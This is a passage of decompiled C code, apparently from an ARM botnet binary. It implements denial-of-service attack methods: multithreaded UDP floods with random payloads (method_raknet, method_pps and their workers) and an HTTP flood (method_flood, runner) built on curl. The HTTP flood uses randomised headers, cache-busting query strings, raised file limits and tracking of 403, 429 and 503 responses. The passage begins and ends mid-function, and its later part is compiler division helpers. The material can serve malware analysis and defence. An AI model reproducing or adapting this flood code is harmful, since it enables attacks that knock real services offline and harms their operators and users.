  uint uVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  byte *pbVar10;
  undefined8 uVar11;
  sockaddr sStack_5c;
  byte local_4c;
  byte local_4b [8];
  undefined4 local_43;
  undefined4 local_3f;
  undefined4 local_3b;
  undefined4 local_37;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_5c);
  if (-1 < __fd) {
    lVar2 = now_ms();
    lVar2 = (longlong)(int)param_1[2] * 1000 + lVar2;
    uVar8 = (uint)lVar2;
    uVar3 = (uint)((ulonglong)lVar2 >> 0x20);
    memset(local_4b,0,0x20);
    local_4c = 1;
    uVar11 = now_ms();
    uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
    uVar5 = 0;
    pbVar10 = &local_4c;
    do {
      uVar9 = 0x20 - uVar5;
      uVar6 = uVar5 - 0x20;
      uVar1 = uVar5 & 0xff;
      uVar5 = uVar5 + 8;
      pbVar10 = pbVar10 + 1;
      *pbVar10 = (byte)((uint)uVar11 >> uVar1) | (byte)(uVar4 << (uVar9 & 0xff)) |
                 (byte)(uVar4 >> (uVar6 & 0xff));
    } while (uVar5 != 0x40);
    local_43 = *(undefined4 *)(DAT_0001353c + 0x134e0);
    local_3f = *(undefined4 *)(DAT_0001353c + 0x134e4);
    local_3b = *(undefined4 *)(DAT_0001353c + 0x134e8);
    local_37 = *(undefined4 *)(DAT_0001353c + 0x134ec);
    uVar11 = now_ms();
    uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
    if (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar11) <= uVar4 - uVar3) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar7 = 0x20;
        do {
          sendto(__fd,&local_4c,0x21,0,&sStack_5c,0x10);
          iVar7 = iVar7 + -1;
        } while (iVar7 != 0);
        safe_pause_us(500);
        uVar11 = now_ms();
        uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
      } while (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar11) <= uVar4 - uVar3);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_raknet @ 00013540 ----

undefined4 method_raknet(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00013590 + 0x13560);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00013594 ----
undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  pthread_t pVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  undefined8 uVar8;
  uint local_48 [2];
  undefined1 local_40;
  undefined1 local_3f;
  undefined1 local_3e;
  undefined1 local_3d;
  undefined1 local_3c;
  undefined1 local_3b;
  undefined1 local_3a;
  undefined1 local_39;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    connect(__fd,&sStack_38,0x10);
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar7 = (uint)lVar1;
    uVar5 = (uint)((ulonglong)lVar1 >> 0x20);
    uVar2 = __time64(0);
    pVar3 = pthread_self();
    local_48[0] = pVar3 ^ uVar2;
    uVar8 = now_ms();
    uVar2 = (uint)((ulonglong)uVar8 >> 0x20);
    if (uVar2 <= uVar5 && (uint)(uVar7 <= (uint)uVar8) <= uVar2 - uVar5) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar6 = 0x40;
        do {
          local_48[1] = 0xffffffff;
          iVar4 = rand_r(local_48);
          local_40 = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3f = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3e = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3d = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3c = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3b = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_3a = (undefined1)iVar4;
          iVar4 = rand_r(local_48);
          local_39 = (undefined1)iVar4;
          send(__fd,local_48 + 1,0xc,0x40);
          iVar6 = iVar6 + -1;
        } while (iVar6 != 0);
        safe_pause_us(10);
        uVar8 = now_ms();
        uVar2 = (uint)((ulonglong)uVar8 >> 0x20);
      } while (uVar2 <= uVar5 && (uint)(uVar7 <= (uint)uVar8) <= uVar2 - uVar5);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_pps @ 0001368c ----

undefined4 method_pps(void *param_1)

{
  int iVar1;
  pthread_t *__ptr;
  undefined4 uVar2;
  pthread_t *ppVar3;
  pthread_t *ppVar4;
  size_t __nmemb;
  pthread_t *ppVar5;
  __start_routine *__start_routine;
  
  iVar1 = sys_cpu_count();
  __nmemb = iVar1 * 3;
  if (0x1f < (int)__nmemb) {
    __nmemb = 0x20;
  }
  if ((int)__nmemb < 6) {
    __nmemb = 6;
  }
  __ptr = (pthread_t *)calloc(__nmemb,4);
  if (__ptr == (pthread_t *)0x0) {
    uVar2 = 0xffffffff;
  }
  else {
    __start_routine = (__start_routine *)(DAT_000136f4 + 0x136c2);
    ppVar3 = __ptr;
    do {
      ppVar4 = ppVar3 + 1;
      pthread_create(ppVar3,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar3 = ppVar4;
      ppVar5 = __ptr;
    } while (ppVar4 != __ptr + __nmemb);
    do {
      ppVar3 = ppVar5 + 1;
      pthread_join(*ppVar5,(void **)0x0);
      ppVar5 = ppVar3;
    } while (ppVar3 != __ptr + __nmemb);
    free(__ptr);
    uVar2 = 0;
  }
  return uVar2;
}

// ---- sink @ 000136f8 ----

size_t sink(void *param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  size_t __n;
  
  __n = param_3 * param_2;
  if ((param_4 != 0) && (*(int *)(param_4 + 0x5b8) + __n < 0x100)) {
    memcpy((void *)(param_4 + 0x4b8 + *(int *)(param_4 + 0x5b8)),param_1,__n);
    iVar1 = *(int *)(param_4 + 0x5b8) + __n;
    *(int *)(param_4 + 0x5b8) = iVar1;
    *(undefined1 *)(param_4 + iVar1 + 0x4b8) = 0;
    return __n;
  }
  return __n;
}

// ---- should_stop @ 00013738 ----

int should_stop(void)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  bool bVar5;
  undefined8 uVar6;
  
  iVar2 = DAT_00013774;
  DataMemoryBarrier(0x1b);
  DataMemoryBarrier(0x1b);
  if (*(int *)(DAT_00013774 + 0x13740) == 0) {
    uVar6 = __time64();
    iVar3 = (int)((ulonglong)uVar6 >> 0x20);
    iVar4 = *(int *)(iVar2 + 0x1374c);
    bVar5 = (uint)uVar6 < *(uint *)(iVar2 + 0x13748);
    if ((int)((iVar3 - iVar4) - (uint)bVar5) < 0 !=
        (SBORROW4(iVar3,iVar4) != SBORROW4(iVar3 - iVar4,(uint)bVar5))) {
      if (*(int *)(iVar2 + 0x13750) == 0) {
        return 0;
      }
      piVar1 = *(int **)(*(int *)(iVar2 + 0x13750) + 0x14);
      if (piVar1 == (int *)0x0) {
        return 0;
      }
      iVar2 = *piVar1;
      if (iVar2 != 0) {
        iVar2 = 1;
      }
      return iVar2;
    }
  }
  return 1;
}

// ---- hdr @ 00013778 ----

uint hdr(char *param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  char *pcVar2;
  uint uVar3;
  
  uVar3 = param_3 * param_2;
  if ((param_4 == 0 || 4 < uVar3) && (param_4 != 0 && uVar3 != 5)) {
    iVar1 = strncasecmp(param_1,(char *)(DAT_000137cc + 0x13796),5);
    if (iVar1 == 0) {
      *(undefined4 *)(param_4 + 0x5bc) = 0;
      *(undefined4 *)(param_4 + 0x5c0) = 0;
    }
    if (((0xd < uVar3) &&
        (iVar1 = strncasecmp(param_1,(char *)(DAT_000137d0 + 0x137b0),0xd), iVar1 == 0)) &&
       (pcVar2 = strstr(param_1,(char *)(DAT_000137d4 + 0x137be)), pcVar2 != (char *)0x0)) {
      *(undefined4 *)(param_4 + 0x5bc) = 1;
    }
  }
  return uVar3;
}

// ---- arm @ 000137d8 ----

void arm(undefined4 *param_1)

{
  long lVar1;
  char *pcVar2;
  undefined4 uVar3;
  char *__s;
  int iVar4;
  undefined1 *puVar5;
  undefined1 *puVar6;
  undefined1 auStack_2c [8];
  undefined1 local_24 [4];
  
  iVar4 = DAT_00013868 + 0x137f2;
  puVar5 = auStack_2c;
  do {
    lVar1 = random();
    puVar6 = puVar5 + 1;
    *puVar5 = *(undefined1 *)(iVar4 + lVar1 % 0x24);
    puVar5 = puVar6;
  } while (puVar6 != local_24);
  local_24[0] = 0;
  __s = (char *)(DAT_0001386c + 0x13834);
  pcVar2 = strchr(__s,0x3f);
  if (pcVar2 == (char *)0x0) {
    uVar3 = 0x3f;
  }
  else {
    uVar3 = 0x26;
  }
  snprintf((char *)(param_1 + 2),0x4b0,(char *)(DAT_00013870 + 0x1383a),__s,uVar3,auStack_2c);
  curl_easy_setopt(*param_1,0x2712,param_1 + 2);
  param_1[0x16e] = 0;
  *(undefined1 *)(param_1 + 0x12e) = 0;
  param_1[0x16f] = 0;
  return;
}

// ---- runner @ 00013874 ----

undefined4 runner(size_t param_1)

{
  int *piVar1;
  bool bVar2;
  undefined4 uVar3;
  int *__ptr;
  int iVar4;
  long lVar5;
  int iVar6;
  int *piVar7;
  char *pcVar8;
  char *pcVar9;
  int *piVar10;
  int *piVar11;
  int *piVar12;
  int iVar13;
  size_t sVar14;
  int iVar15;
  int local_2e0 [24];
  char local_280 [604];
  
  uVar3 = curl_multi_init();
  curl_multi_setopt(uVar3,3,2);
  iVar13 = (int)param_1 / 100 + 1;
  curl_multi_setopt(uVar3,7,iVar13);
  curl_multi_setopt(uVar3,0xd,iVar13);
  __ptr = (int *)calloc(param_1,0x5c4);
  if (__ptr != (int *)0x0) {
    if (0 < (int)param_1) {
      sVar14 = 0;
      iVar13 = DAT_00013c80 + 0x138de;
      pcVar9 = (char *)(DAT_00013c84 + 0x138ee);
      piVar10 = __ptr;
      do {
        iVar4 = curl_easy_init();
        *piVar10 = iVar4;
        if (iVar4 != 0) {
          lVar5 = random();
          snprintf(local_280,600,pcVar9,*(undefined4 *)(iVar13 + lVar5 * 4 + (lVar5 / 3) * -0xc));
          lVar5 = random();
          snprintf((char *)local_2e0,0x60,(char *)(DAT_00013c88 + 0x1393c),
                   *(undefined4 *)(iVar13 + (lVar5 % 3) * 4 + 0xc));
          piVar10[1] = 0;
          iVar6 = curl_slist_append(0,local_280);
          iVar4 = DAT_00013c8c;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x1395e);
          iVar4 = DAT_00013c90;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x13968);
          iVar4 = DAT_00013c94;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x13972);
          iVar4 = DAT_00013c98;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x1397c);
          iVar4 = DAT_00013c9c;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x13986);
          iVar4 = DAT_00013ca0;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x13990);
          iVar4 = DAT_00013ca4;
          piVar10[1] = iVar6;
          iVar6 = curl_slist_append(iVar6,iVar4 + 0x1399a);
          iVar4 = DAT_00013ca8;
          piVar10[1] = iVar6;
          iVar4 = curl_slist_append(iVar6,iVar4 + 0x139a4);
          piVar10[1] = iVar4;
          iVar6 = curl_slist_append(iVar4,local_2e0);
          iVar4 = DAT_00013cac;
          piVar10[1] = iVar6;
          iVar4 = curl_slist_append(iVar6,iVar4 + 0x139b6);
          iVar6 = *piVar10;
          piVar10[1] = iVar4;
          curl_easy_setopt(iVar6,0x54,3);
          curl_easy_setopt(iVar6,0xed,1);
          curl_easy_setopt(iVar6,0x4e2b,DAT_00013cb0 + 0x139de);
          curl_easy_setopt(iVar6,0x4e6f,DAT_00013cb4 + 0x139ec);
          curl_easy_setopt(iVar6,0xd,0x14);
          curl_easy_setopt(iVar6,99,1);
          curl_easy_setopt(iVar6,0x34,1);
          curl_easy_setopt(iVar6,0x44,3);
          curl_easy_setopt(iVar6,0x2776,DAT_00013cb8 + 0x13a22);
          curl_easy_setopt(iVar6,0xd5,1);
          curl_easy_setopt(iVar6,0x2727,iVar4);
          curl_easy_setopt(*piVar10,0x2711,piVar10);
          curl_easy_setopt(*piVar10,0x272d,piVar10);
          arm(piVar10);
          curl_multi_add_handle(uVar3,*piVar10);
        }
        sVar14 = sVar14 + 1;
        piVar10 = piVar10 + 0x171;
      } while (param_1 != sVar14);
    }
    iVar13 = DAT_00013cc4;
    piVar10 = (int *)(DAT_00013cbc + 0x13ea0);
    piVar11 = (int *)(DAT_00013cc0 + 0x13ea6);
    local_2e0[0] = 0;
    pcVar9 = (char *)(DAT_00013cc8 + 0x13aa4);
    do {
      curl_multi_perform(uVar3,local_2e0);
      local_280[0] = '\0';
      local_280[1] = '\0';
      local_280[2] = '\0';
      local_280[3] = '\0';
LAB_00013ab2:
      piVar7 = (int *)curl_multi_info_read(uVar3,local_280);
      if (piVar7 != (int *)0x0) {
        while (*piVar7 == 1) {
          iVar4 = piVar7[1];
          if (0 < (int)param_1) {
            iVar6 = 0;
            piVar12 = __ptr;
LAB_00013ade:
            piVar1 = __ptr + iVar6;
            iVar6 = iVar6 + 0x171;
            if (*piVar1 != iVar4) goto LAB_00013ad4;
            iVar6 = piVar7[2];
            if ((piVar12[0x16f] != 0) || (iVar15 = piVar12[0x170], iVar15 == 0x1f7)) {
LAB_00013b18:
              if (iVar6 == 0) {
                DataMemoryBarrier(0x1b);
                do {
                  ExclusiveAccess(piVar11);
                  bVar2 = (bool)hasExclusiveAccess(piVar11);
                } while (!bVar2);
                *piVar11 = *piVar11 + 1;
                DataMemoryBarrier(0x1b);
                iVar6 = should_stop();
                if (iVar6 != 0) goto LAB_00013c12;
LAB_00013b3e:
                curl_multi_remove_handle(uVar3,iVar4);
                goto LAB_00013b46;
              }
              goto LAB_00013c20;
            }
            pcVar8 = strstr((char *)(piVar12 + 0x12e),pcVar9);
            if ((pcVar8 != (char *)0x0) ||
               (pcVar8 = strstr((char *)(piVar12 + 0x12e),(char *)(DAT_00013ccc + 0x13bd2)),
               pcVar8 != (char *)0x0)) goto LAB_00013b18;
            if (iVar6 != 0) goto LAB_00013c20;
            if (iVar15 == 0x1ad || iVar15 == 0x193) {
              DataMemoryBarrier(0x1b);
              piVar7 = (int *)((int)&DAT_00014010 + DAT_00013cd0 + 2);
              do {
                ExclusiveAccess(piVar7);
                bVar2 = (bool)hasExclusiveAccess(piVar7);
              } while (!bVar2);
              *piVar7 = *piVar7 + 1;
              DataMemoryBarrier(0x1b);
              iVar6 = should_stop();
              if (iVar6 == 0) goto LAB_00013b3e;
              goto LAB_00013c12;
            }
            goto LAB_00013c5e;
          }
LAB_00013c56:
          piVar12 = (int *)piVar7[2];
          if (piVar12 == (int *)0x0) {
LAB_00013c5e:
            DataMemoryBarrier(0x1b);
            do {
              ExclusiveAccess(piVar10);
              bVar2 = (bool)hasExclusiveAccess(piVar10);
            } while (!bVar2);
            *piVar10 = *piVar10 + 1;
          }
          else {
            piVar12 = (int *)0x0;
LAB_00013c20:
            DataMemoryBarrier(0x1b);
            piVar7 = (int *)(iVar13 + 0x13eb2);
            do {
              ExclusiveAccess(piVar7);
              bVar2 = (bool)hasExclusiveAccess(piVar7);
            } while (!bVar2);
            *piVar7 = *piVar7 + 1;
          }
          DataMemoryBarrier(0x1b);
          iVar6 = should_stop();
          if (iVar6 != 0) {
LAB_00013c12:
            curl_multi_remove_handle(uVar3,iVar4);
            break;
          }
          curl_multi_remove_handle(uVar3,iVar4);
          if (piVar12 != (int *)0x0) {
LAB_00013b46:
            arm(piVar12);
          }
          curl_multi_add_handle(uVar3,iVar4);
          piVar7 = (int *)curl_multi_info_read(uVar3,local_280);
          if (piVar7 == (int *)0x0) goto LAB_00013b60;
        }
        goto LAB_00013ab2;
      }
LAB_00013b60:
      if (local_2e0[0] == 0) break;
      curl_multi_poll(uVar3,piVar7,piVar7,100,piVar7);
      iVar4 = should_stop();
    } while (iVar4 == 0);
    if (0 < (int)param_1) {
      piVar10 = __ptr + 1;
      sVar14 = 0;
      do {
        if (piVar10[-1] != 0) {
          curl_multi_remove_handle(uVar3);
          curl_easy_cleanup(piVar10[-1]);
          if (*piVar10 != 0) {
            curl_slist_free_all();
          }
        }
        sVar14 = sVar14 + 1;
        piVar10 = piVar10 + 0x171;
      } while (param_1 != sVar14);
    }
    free(__ptr);
    curl_multi_cleanup(uVar3);
  }
  return 0;
LAB_00013ad4:
  piVar12 = piVar12 + 0x171;
  if (param_1 * 0x171 - iVar6 == 0) goto LAB_00013c56;
  goto LAB_00013ade;
}

// ---- method_flood @ 00013cd4 ----
undefined4 method_flood(int *param_1)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  pthread_t *__ptr;
  byte *__src;
  byte bVar5;
  byte bVar6;
  undefined4 *puVar7;
  int iVar8;
  int iVar9;
  byte *pbVar10;
  pthread_t *ppVar11;
  pthread_t *ppVar12;
  byte *pbVar13;
  void *__arg;
  char *__s;
  size_t sVar14;
  byte *pbVar15;
  __start_routine *__start_routine;
  undefined8 uVar16;
  rlimit64 local_30;
  
  iVar8 = DAT_0001400c;
  iVar2 = DAT_00014008;
  if (((param_1 == (int *)0x0) || (*param_1 == 0)) || (param_1[1] < 1)) {
    return 0xffffffff;
  }
  iVar9 = param_1[2];
  if (0 < iVar9) {
    puVar7 = (undefined4 *)(DAT_0001400c + 0x13d02);
    *(int *)(DAT_00014008 + 0x13d00) = param_1[1];
    *(int **)(iVar8 + 0x13d12) = param_1;
    *(int *)(iVar2 + 0x13d04) = iVar9;
    *(undefined4 *)(iVar2 + 0x13d08) = 2000;
    DataMemoryBarrier(0x1b);
    *puVar7 = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_00014122 + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_00014116 + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_0001411e + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_0001411a + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    pbVar10 = (byte *)*param_1;
    iVar2 = strncmp((char *)pbVar10,(char *)(DAT_00014010 + 0x13d52),8);
    if (iVar2 == 0) {
      pbVar10 = pbVar10 + 8;
      bVar1 = false;
    }
    else {
      bVar1 = false;
      iVar2 = strncmp((char *)pbVar10,(char *)(DAT_00014014 + 0x13d6a),7);
      if (iVar2 == 0) {
        pbVar10 = pbVar10 + 7;
        bVar1 = true;
      }
    }
    bVar5 = *pbVar10;
    pbVar13 = pbVar10;
    if (bVar5 != 0 && bVar5 != 0x2f) {
      do {
        if (((byte)(bVar5 - 0x23) < 0x1d) &&
           ((int)((0x10800001U >> (uint)(byte)(bVar5 - 0x23)) << 0x1f) < 0)) break;
        pbVar13 = pbVar13 + 1;
        bVar5 = *pbVar13;
      } while (bVar5 != 0 && bVar5 != 0x2f);
      sVar14 = (int)pbVar13 - (int)pbVar10;
      if (sVar14 - 1 < 0xff) {
        iVar2 = DAT_00014018 + sVar14;
        memcpy(&UNK_000141dc + DAT_00014018,pbVar10,sVar14);
        (&UNK_000141dc)[iVar2] = 0;
        if (*pbVar13 == 0x3a) {
          bVar5 = pbVar13[1];
          __src = pbVar13 + 1;
          bVar6 = bVar5 & 0xef;
          pbVar10 = __src;
          if (bVar6 != 0x2f && (bVar5 != 0 && bVar5 != 0x23)) {
            do {
              pbVar15 = pbVar10;
              pbVar10 = pbVar15 + 1;
              bVar5 = *pbVar10;
              bVar6 = bVar5 & 0xef;
            } while (bVar6 != 0x2f && (bVar5 != 0 && bVar5 != 0x23));
            if (__src < pbVar10) {
              sVar14 = (int)pbVar15 - (int)pbVar13;
              if (6 < (int)sVar14) {
                sVar14 = 7;
              }
              memcpy(&local_30,__src,sVar14);
              *(undefined1 *)((int)&local_30.rlim_cur + sVar14) = 0;
              iVar2 = __isoc23_strtol(&local_30,0,10);
              bVar6 = pbVar15[1] & 0xef;
              if (iVar2 - 1U < 0xffff) {
                *(int *)(DAT_00014044 + 0x13fb4) = iVar2;
              }
            }
          }
        }
        else {
          bVar6 = *pbVar13 & 0xef;
          pbVar10 = pbVar13;
        }
        if (bVar6 == 0x2f) {
          snprintf((char *)(DAT_00014048 + 0x13fd0),0x200,(char *)(DAT_0001404c + 0x13fc6),pbVar10);
        }
        iVar2 = DAT_0001401c;
        if (*(char *)(DAT_0001401c + 0x13dee) == '?') {
          __s = (char *)(DAT_0001401c + 0x13dee);
          sVar14 = strlen(__s);
          memmove((void *)(iVar2 + 0x13def),__s,sVar14 + 1);
          *(undefined1 *)(iVar2 + 0x13dee) = 0x2f;
        }
        iVar2 = DAT_00014024;
        if (bVar1) {
          iVar8 = DAT_00014020 + 0x13df4;
        }
        else {
          iVar8 = DAT_00014040 + 0x13f22;
        }
        snprintf((char *)(DAT_00014028 + 0x13e1a),0x400,(char *)(DAT_0001402c + 0x13e16),iVar8,
                 &UNK_0001422a + DAT_00014028,*(undefined4 *)(DAT_00014024 + 0x13dfe),
                 DAT_00014024 + 0x13e0a);
        local_30.rlim_cur._0_4_ = (*(int *)(iVar2 + 0x13e06) + 0x200) * 2;
        local_30.rlim_cur._4_4_ = (int)local_30.rlim_cur >> 0x1f;
        local_30.rlim_max._0_4_ = (int)local_30.rlim_cur;
        local_30.rlim_max._4_4_ = local_30.rlim_cur._4_4_;
        setrlimit64(RLIMIT_NOFILE,&local_30);
        uVar3 = __time64(0);
        uVar4 = getpid();
        srandom(uVar4 ^ uVar3);
        curl_global_init(3);
        __arg = *(void **)(iVar2 + 0x13e06);
        if ((int)__arg < 400) {
          sVar14 = 1;
        }
        else if ((int)__arg < 0xe10) {
          sVar14 = (int)__arg / 400;
          __arg = (void *)__divsi3(__arg,sVar14);
        }
        else {
          sVar14 = 8;
          __arg = (void *)((int)__arg >> 3);
        }
        if ((int)__arg < 1) {
          __arg = (void *)0x1;
        }
        uVar16 = __time64(0);
        iVar2 = DAT_00014034;
        uVar3 = *(uint *)(DAT_00014030 + 0x13e9a);
        *(uint *)(DAT_00014034 + 0x13eaa) = uVar3 + (uint)uVar16;
        *(uint *)(iVar2 + 0x13eae) =
             (int)((ulonglong)uVar16 >> 0x20) +
             ((int)uVar3 >> 0x1f) + (uint)CARRY4(uVar3,(uint)uVar16);
        __ptr = (pthread_t *)calloc(sVar14,4);
        if (__ptr != (pthread_t *)0x0) {
          __start_routine = (__start_routine *)(DAT_00014038 + 0x13ec2);
          ppVar12 = __ptr;
          do {
            ppVar11 = ppVar12 + 1;
            pthread_create(ppVar12,(pthread_attr_t *)0x0,__start_routine,__arg);
            ppVar12 = ppVar11;
          } while (ppVar11 != __ptr + sVar14);
          iVar2 = should_stop();
          while (iVar2 == 0) {
            sleep(1);
            iVar2 = should_stop();
          }
          ppVar12 = __ptr + -1;
          ppVar11 = ppVar12 + sVar14;
          do {
            ppVar12 = ppVar12 + 1;
            pthread_join(*ppVar12,(void **)0x0);
          } while (ppVar12 != ppVar11);
          free(__ptr);
          curl_global_cleanup();
          *(undefined4 *)(DAT_0001403c + 0x13f20) = 0;
          return 0;
        }
        curl_global_cleanup();
      }
    }
  }
  return 0xffffffff;
}

// ---- __divsi3 @ 00014050 ----

uint __divsi3(uint param_1,uint param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  bool bVar4;
  
  if (param_2 == 0) {
    bVar4 = (int)param_1 < 0;
    if (0 < (int)param_1) {
      param_1 = 0x7fffffff;
    }
    if (bVar4) {
      param_1 = 0x80000000;
    }
    uVar1 = __aeabi_ldiv0(param_1);
    return uVar1;
  }
  uVar3 = param_1 ^ param_2;
  uVar1 = param_2;
  if ((int)param_2 < 0) {
    uVar1 = -param_2;
  }
  if (uVar1 - 1 == 0) {
    if ((int)param_2 < 0) {
      param_1 = -param_1;
    }
    return param_1;
  }
  uVar2 = param_1;
  if ((int)param_1 < 0) {
    uVar2 = -param_1;
  }
  if (uVar2 <= uVar1) {
    if (uVar2 < uVar1) {
      param_1 = 0;
    }
    if (uVar2 == uVar1) {
      param_1 = (int)uVar3 >> 0x1f | 1;
    }
    return param_1;
  }
  if ((uVar1 & uVar1 - 1) == 0) {
    uVar2 = uVar2 >> (0x1fU - LZCOUNT(uVar1) & 0xff);
    if ((int)uVar3 < 0) {
      uVar2 = -uVar2;
    }
    return uVar2;
  }
  uVar1 = (*(code *)(&UNK_00014098 + (0x1f - (LZCOUNT(uVar1) - LZCOUNT(uVar2))) * 0x10))(0);
  return uVar1;
}

// ---- .divsi3_skip_div0_test @ 00014056 ----

uint _divsi3_skip_div0_test(uint param_1,uint param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  char in_NG;
  
  uVar3 = param_1 ^ param_2;
  uVar1 = param_2;
  if (in_NG != '\0') {
    uVar1 = -param_2;
  }
  if (uVar1 - 1 == 0) {
    if ((int)param_2 < 0) {
      param_1 = -param_1;
    }
    return param_1;
  }
  uVar2 = param_1;
  if ((int)param_1 < 0) {
    uVar2 = -param_1;
  }
  if (uVar2 <= uVar1) {
    if (uVar2 < uVar1) {
      param_1 = 0;
    }
    if (uVar2 == uVar1) {
      param_1 = (int)uVar3 >> 0x1f | 1;
    }
    return param_1;
  }
  if ((uVar1 & uVar1 - 1) == 0) {
    uVar2 = uVar2 >> (0x1fU - LZCOUNT(uVar1) & 0xff);
    if ((int)uVar3 < 0) {
      uVar2 = -uVar2;
    }
    return uVar2;
  }
  uVar1 = (*(code *)(&UNK_00014098 + (0x1f - (LZCOUNT(uVar1) - LZCOUNT(uVar2))) * 0x10))(0);
  return uVar1;
}

// ---- __aeabi_idivmod @ 000142e4 ----

void __aeabi_idivmod(int param_1,int param_2)

{
  bool bVar1;
  
  if (param_2 != 0) {
    _divsi3_skip_div0_test();
    return;
  }
  bVar1 = param_1 < 0;
  if (0 < param_1) {
    param_1 = 0x7fffffff;
  }
  if (bVar1) {
    param_1 = -0x80000000;
  }
  __aeabi_ldiv0(param_1);
  return;
}

// ---- __aeabi_uldivmod @ 000142fc ----

void __aeabi_uldivmod(int param_1,int param_2,int param_3,int param_4)

{
  if ((param_4 == 0) && (param_3 == 0)) {
    if (param_2 != 0 || param_1 != 0) {
      param_2 = -1;
      param_1 = -1;
    }
    __aeabi_ldiv0(param_1,param_2);
    return;
  }
  __udivmoddi4();
  return;
}

// ---- __aeabi_ldiv0 @ 0001432c ----

void __aeabi_ldiv0(void)

{
  raise(8);
  return;
}

// ---- __udivmoddi4 @ 00014338 ----

undefined8 __udivmoddi4(uint param_1,uint param_2,uint param_3,uint param_4,uint *param_5)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  bool bVar12;
  
  if (param_4 < param_2 || param_2 - param_4 < (uint)(param_3 <= param_1)) {
    iVar7 = LZCOUNT(param_4);
    if (param_4 == 0) {
      iVar7 = LZCOUNT(param_3) + 0x20;
    }
    iVar3 = LZCOUNT(param_2);
    if (param_2 == 0) {
      iVar3 = LZCOUNT(param_1) + 0x20;
    }
    uVar8 = iVar7 - iVar3;
    uVar10 = uVar8 - 0x20;
    uVar11 = 0x20 - uVar8;
    uVar9 = param_3 << (uVar8 & 0xff);
    uVar5 = param_4 << (uVar8 & 0xff) | param_3 << (uVar10 & 0xff) | param_3 >> (uVar11 & 0xff);
    if (uVar5 < param_2 || param_2 - uVar5 < (uint)(uVar9 <= param_1)) {
      bVar12 = param_1 < uVar9;
      param_1 = param_1 - uVar9;
      param_2 = (param_2 - uVar5) - (uint)bVar12;
      uVar2 = 1 << (uVar10 & 0xff) | 1U >> (uVar11 & 0xff);
      uVar1 = 1 << (uVar8 & 0xff);
    }
    else {
      uVar1 = 0;
      uVar2 = uVar1;
    }
    if (uVar8 != 0) {
      uVar4 = uVar9 >> 1 | uVar5 << 0x1f;
      uVar5 = uVar5 >> 1;
      uVar9 = uVar8;
      do {
        while (uVar5 < param_2 || param_2 - uVar5 < (uint)(uVar4 <= param_1)) {
          bVar12 = param_1 < uVar4;
          uVar6 = param_1 - uVar4;
          param_1 = uVar6 * 2 + 1;
          param_2 = ((param_2 - uVar5) - (uint)bVar12) * 2 + (uint)CARRY4(uVar6,uVar6) +
                    (uint)(0xfffffffe < uVar6 * 2);
          uVar9 = uVar9 - 1;
          if (uVar9 == 0) goto LAB_000143dc;
        }
        bVar12 = CARRY4(param_1,param_1);
        param_1 = param_1 * 2;
        param_2 = param_2 * 2 + (uint)bVar12;
        uVar9 = uVar9 - 1;
